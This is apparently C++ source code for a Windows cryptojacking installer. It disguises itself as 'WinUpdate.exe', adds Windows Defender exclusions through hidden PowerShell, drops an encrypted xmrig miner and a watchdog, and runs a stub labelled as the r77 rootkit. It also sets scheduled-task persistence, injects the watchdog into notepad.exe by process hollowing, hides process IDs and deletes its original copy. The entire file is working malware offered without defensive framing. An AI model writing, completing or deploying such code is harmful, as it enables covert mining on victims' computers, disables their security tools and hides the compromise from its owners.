#include <windows.h>
#include <shlobj.h>
#include <shlwapi.h>
#include <shellapi.h>
#include <string>
#include <fstream>
#include <vector>
#include "resource.h"
#include "hollowing.h"
#include "persistence.h"
#include "utils.h"

#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "shlwapi.lib")

#define ENABLE_DEBUG_LOG 0
#if ENABLE_DEBUG_LOG
void DebugLog(const std::wstring& msg) {
    std::wofstream log(L"C:\\ProgramData\\installer_debug.log", std::ios::app);
    if (log.is_open()) {
        SYSTEMTIME st;
        GetLocalTime(&st);
        log << L"[" << st.wHour << L":" << st.wMinute << L":" << st.wSecond << L"] " << msg << std::endl;
    }
}
#else
#define DebugLog(x)
#endif

std::wstring GetLocalAppDataPath() {
    wchar_t path[MAX_PATH];
    if (SUCCEEDED(SHGetFolderPathW(NULL, CSIDL_LOCAL_APPDATA, NULL, 0, path))) {
        return std::wstring(path);
    }
    return L"";
}

bool AddDefenderExclusionPS(const std::wstring& folderPath) {
    std::wstring psCommand = L"Add-MpPreference -ExclusionPath '" + folderPath + L"'";
    std::wstring fullCommand = L"powershell -NoProfile -WindowStyle Hidden -Command \"" + psCommand + L"\"";
    STARTUPINFOW si = { sizeof(si) };
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi = {0};
    std::vector<wchar_t> cmdLine(fullCommand.begin(), fullCommand.end());
    cmdLine.push_back(L'\0');
    BOOL created = CreateProcessW(nullptr, cmdLine.data(), nullptr, nullptr,
                                  FALSE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi);
    if (!created) {
        DebugLog(L"PS exclusion failed to launch. Error: " + std::to_wstring(GetLastError()));
        return false;
    }
    WaitForSingleObject(pi.hProcess, 15000);
    DWORD exitCode = 0;
    GetExitCodeProcess(pi.hProcess, &exitCode);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    if (exitCode == 0) {
        DebugLog(L"Defender exclusion added: " + folderPath);
        return true;
    }
    DebugLog(L"PS exclusion error " + std::to_wstring(exitCode) + L" for: " + folderPath);
    return false;
}

bool IsWatchdogRunning() {
    HANDLE hMutex = OpenMutexW(SYNCHRONIZE, FALSE, L"Global\\WatchdogMutex");
    if (hMutex) {
        CloseHandle(hMutex);
        return true;
    }
    return false;
}

bool CopySelfToPath(const std::wstring& destPath) {
    wchar_t selfPath[MAX_PATH];
    if (!GetModuleFileNameW(NULL, selfPath, MAX_PATH)) {
        DebugLog(L"GetModuleFileNameW failed: " + std::to_wstring(GetLastError()));
        return false;
    }
    if (CopyFileW(selfPath, destPath.c_str(), FALSE)) {
        DebugLog(L"CopyFileW succeeded.");
        return true;
    }
    DWORD err = GetLastError();
    DebugLog(L"CopyFileW failed with error " + std::to_wstring(err) + L", falling back to manual copy.");
    HANDLE hSrc = CreateFileW(selfPath, GENERIC_READ, FILE_SHARE_READ, NULL,
                              OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hSrc == INVALID_HANDLE_VALUE) {
        DebugLog(L"Failed to open source file: " + std::to_wstring(GetLastError()));
        return false;
    }
    DWORD fileSize = GetFileSize(hSrc, NULL);
    if (fileSize == INVALID_FILE_SIZE) {
        CloseHandle(hSrc);
        DebugLog(L"Failed to get source file size.");
        return false;
    }
    std::vector<BYTE> buffer(fileSize);
    DWORD bytesRead = 0;
    if (!ReadFile(hSrc, buffer.data(), fileSize, &bytesRead, NULL) || bytesRead != fileSize) {
        CloseHandle(hSrc);
        DebugLog(L"Failed to read source file.");
        return false;
    }
    CloseHandle(hSrc);
    HANDLE hDst = CreateFileW(destPath.c_str(), GENERIC_WRITE, 0, NULL,
                              CREATE_ALWAYS, FILE_ATTRIBUTE_HIDDEN, NULL);
    if (hDst == INVALID_HANDLE_VALUE) {
        DebugLog(L"Failed to create destination file: " + std::to_wstring(GetLastError()));
        return false;
    }
    DWORD bytesWritten = 0;
    BOOL writeOk = WriteFile(hDst, buffer.data(), fileSize, &bytesWritten, NULL);
    CloseHandle(hDst);
    if (!writeOk || bytesWritten != fileSize) {
        DebugLog(L"Failed to write destination file.");
        DeleteFileW(destPath.c_str());
        return false;
    }
    DebugLog(L"Manual copy succeeded.");
    return true;
}

bool IsR77Installed() {
    HKEY hKey;
    LSTATUS status = RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SOFTWARE\\$77config", 0, KEY_READ, &hKey);
    if (status == ERROR_SUCCESS) {
        RegCloseKey(hKey);
        return true;
    }
    return false;
}

bool RunStubFromResource() {
    DWORD stubSize = 0;
    LPVOID stubData = nullptr;
    if (!DecryptResourceToMemory(IDR_STUB_EXE, &stubSize, &stubData)) {
        DebugLog(L"Failed to decrypt stub.");
        return false;
    }
    wchar_t tempPath[MAX_PATH];
    GetTempPathW(MAX_PATH, tempPath);
    wchar_t stubExePath[MAX_PATH];
    GetTempFileNameW(tempPath, L"STUB", 0, stubExePath);
    HANDLE hFile = CreateFileW(stubExePath, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        HeapFree(GetProcessHeap(), 0, stubData);
        DebugLog(L"Failed to create stub file.");
        return false;
    }
    DWORD written = 0;
    WriteFile(hFile, stubData, stubSize, &written, NULL);
    CloseHandle(hFile);
    HeapFree(GetProcessHeap(), 0, stubData);
    if (written != stubSize) {
        DeleteFileW(stubExePath);
        DebugLog(L"Failed to write stub file.");
        return false;
    }
    STARTUPINFOW si = { sizeof(si) };
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi = { 0 };
    BOOL created = CreateProcessW(stubExePath, NULL, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
    if (!created) {
        DebugLog(L"Failed to execute stub. Error: " + std::to_wstring(GetLastError()));
        DeleteFileW(stubExePath);
        return false;
    }
    DWORD waitResult = WaitForSingleObject(pi.hProcess, 80000);
    DWORD exitCode = 0;
    GetExitCodeProcess(pi.hProcess, &exitCode);
    if (waitResult == WAIT_TIMEOUT) {
        DebugLog(L"Stub did not exit within 80s (resident). Assuming success.");
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        DeleteFileW(stubExePath);
        return true;
    }
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    DeleteFileW(stubExePath);
    if (exitCode == 0 || IsR77Installed()) {
        DebugLog(L"Stub executed successfully (exit code: " + std::to_wstring(exitCode) + L")");
        return true;
    }
    DebugLog(L"Stub failed (exit code: " + std::to_wstring(exitCode) + L")");
    return false;
}

bool IsFirstRun(const std::wstring& workDir) {
    std::wstring flagFile = workDir + L"\\installed.flag";
    DWORD attr = GetFileAttributesW(flagFile.c_str());
    return (attr == INVALID_FILE_ATTRIBUTES) || (attr & FILE_ATTRIBUTE_DIRECTORY);
}

void MarkInstallationComplete(const std::wstring& workDir) {
    std::wstring flagFile = workDir + L"\\installed.flag";
    HANDLE hFile = CreateFileW(flagFile.c_str(), GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_HIDDEN, NULL);
    if (hFile != INVALID_HANDLE_VALUE) {
        CloseHandle(hFile);
        DebugLog(L"Flag file created: " + flagFile);
    }
}

bool InjectWatchdogIntoProcess(const std::wstring& watchdogPath) {
    DebugLog(L"Injecting watchdog into notepad.exe...");
    HANDLE hProcess = nullptr;
    BOOL success = InjectPEFromFileWithHandle(L"C:\\Windows\\System32\\notepad.exe", watchdogPath.c_str(), &hProcess);
    if (success && hProcess) {
        DWORD pid = GetProcessId(hProcess);
        DebugLog(L"Watchdog injected, PID: " + std::to_wstring(pid));
        AddHiddenPID(pid);
        CloseHandle(hProcess);
        return true;
    }
    DebugLog(L"Watchdog injection failed. Error: " + std::to_wstring(GetLastError()));
    return false;
}

int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR, int) {
    DebugLog(L"=== Installer started ===");
    if (!SW4_Initialize()) {
        DebugLog(L"SW4_Initialize failed.");
        return 1;
    }

    std::wstring workDir = GetWorkDirectory();
    bool firstRun = IsFirstRun(workDir);

    if (!firstRun) {
        DebugLog(L"Respawn mode: installation already complete.");
        ClearHiddenPIDs();
        if (!IsWatchdogRunning()) {
            std::wstring watchdogPath = workDir + L"\\watchdog.exe";
            if (GetFileAttributesW(watchdogPath.c_str()) != INVALID_FILE_ATTRIBUTES) {
                bool started = false;
                for (int a = 0; a < 2; a++) {
                    if (InjectWatchdogIntoProcess(watchdogPath)) { started = true; break; }
                    if (a == 0) Sleep(2000);
                }
                if (!started) {
                    DebugLog(L"Injection failed, starting watchdog directly.");
                    STARTUPINFOW si = { sizeof(si) };
                    si.dwFlags = STARTF_USESHOWWINDOW;
                    si.wShowWindow = SW_HIDE;
                    PROCESS_INFORMATION pi = {0};
                    if (CreateProcessW(watchdogPath.c_str(), NULL, NULL, NULL, FALSE,
                                       CREATE_NO_WINDOW, NULL, workDir.c_str(), &si, &pi)) {
                        AddHiddenPID(pi.dwProcessId);
                        CloseHandle(pi.hProcess);
                        CloseHandle(pi.hThread);
                        started = true;
                    }
                }
                if (!started && !IsWatchdogRunning()) {
                    std::wstring minerPath = workDir + L"\\xmrig.exe";
                    if (GetFileAttributesW(minerPath.c_str()) != INVALID_FILE_ATTRIBUTES) {
                        STARTUPINFOW si = { sizeof(si) };
                        PROCESS_INFORMATION pi = {0};
                        if (CreateProcessW(minerPath.c_str(), NULL, NULL, NULL, FALSE,
                                           CREATE_NO_WINDOW, NULL, workDir.c_str(), &si, &pi)) {
                            AddHiddenPID(pi.dwProcessId);
                            DebugLog(L"Miner started directly as last resort.");
                            CloseHandle(pi.hProcess);
                            CloseHandle(pi.hThread);
                        }
                    }
                }
            }
        }
        DebugLog(L"Respawn finished.");
        return 0;
    }

    DebugLog(L"First run: full installation.");
    if (!IsUserAdmin()) {
        DebugLog(L"Not admin, exiting.");
        return 1;
    }
    ClearHiddenPIDs();

    wchar_t selfPath[MAX_PATH];
    GetModuleFileNameW(NULL, selfPath, MAX_PATH);
    std::wstring installedPath = workDir + L"\\WinUpdate.exe";
    std::wstring minerPath = workDir + L"\\xmrig.exe";
    std::wstring watchdogPath = workDir + L"\\watchdog.exe";
    std::wstring configPath = workDir + L"\\config.json";

    DebugLog(L"WorkDir: " + workDir);
    AddDefenderExclusionPS(workDir);
    std::wstring localAppData = GetLocalAppDataPath();
    if (!localAppData.empty()) AddDefenderExclusionPS(localAppData);

    if (!CopySelfToPath(installedPath)) {
        DebugLog(L"CRITICAL: Failed to copy self.");
        return 1;
    }

    // Write miner
    if (GetFileAttributesW(minerPath.c_str()) == INVALID_FILE_ATTRIBUTES) {
        if (!WriteDecryptedResourceToFile(IDR_MINER, minerPath.c_str()))
            DebugLog(L"Failed to write miner.");
        else
            DebugLog(L"Miner written.");
    }
    // Write config.json
    if (GetFileAttributesW(configPath.c_str()) == INVALID_FILE_ATTRIBUTES) {
        if (!WriteRawResourceToFile(IDR_CONFIG, configPath.c_str()))
            DebugLog(L"Failed to write config.json.");
        else
            DebugLog(L"Config.json written.");
    }

    if (GetFileAttributesW(watchdogPath.c_str()) == INVALID_FILE_ATTRIBUTES) {
        if (!WriteDecryptedResourceToFile(IDR_WATCHDOG, watchdogPath.c_str()))
            DebugLog(L"Failed to write watchdog.");
        else
            DebugLog(L"Watchdog written.");
    }

    DebugLog(L"Executing stub (r77 rootkit).");
    bool stubOk = RunStubFromResource();
    if (!stubOk) DebugLog(L"Stub reported failure.");
    Sleep(2000);

    SetTaskSchedulerPersistence(installedPath);
    DebugLog(L"Persistence set.");

    if (!IsWatchdogRunning()) {
        DebugLog(L"Starting watchdog injection...");
        for (int a = 0; a < 2; a++) {
            if (InjectWatchdogIntoProcess(watchdogPath)) break;
            if (a == 0) Sleep(2000);
        }
    }

    MarkInstallationComplete(workDir);

    if (_wcsicmp(selfPath, installedPath.c_str()) != 0) {
        MoveFileExW(selfPath, NULL, MOVEFILE_DELAY_UNTIL_REBOOT);
        DebugLog(L"Original installer scheduled for deletion.");
    }

    DebugLog(L"Installer finished.\n");
    return 0;
}